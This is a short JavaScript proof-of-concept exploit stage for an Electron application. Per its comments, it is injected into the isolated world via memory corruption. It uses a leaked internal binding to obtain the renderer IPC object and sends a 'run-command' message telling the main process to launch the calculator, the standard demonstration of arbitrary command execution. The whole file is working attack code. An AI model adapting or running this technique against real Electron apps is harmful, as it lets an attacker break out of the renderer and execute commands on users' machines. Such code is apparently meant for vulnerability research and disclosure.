/*
javascript imported in isolated world via memory corruption
Arbitrary ipc communication with main process leaking ipcRenderer 
*/
//alert();
//zz == binding
console.log(zz.process.argv)
let ipc1 = zz.get('electron_renderer_ipc').createForRenderFrame();

ipc1.send(false, 'run-command', ['calc']);

